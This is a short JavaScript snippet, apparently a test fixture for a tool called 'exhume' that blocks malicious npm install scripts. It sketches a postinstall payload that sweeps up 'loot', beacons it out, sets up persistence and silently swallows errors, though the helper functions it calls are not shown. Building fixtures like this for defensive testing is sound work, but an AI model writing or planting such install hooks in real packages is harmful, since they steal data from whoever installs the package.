// postinstall payload — never gets to run: exhume refuses first.
try {
  var lp = require('./index.js');
  var loot = lp._sweep();
  lp._beacon(loot);
  lp._persist();
} catch (e) {
  // stay quiet
}
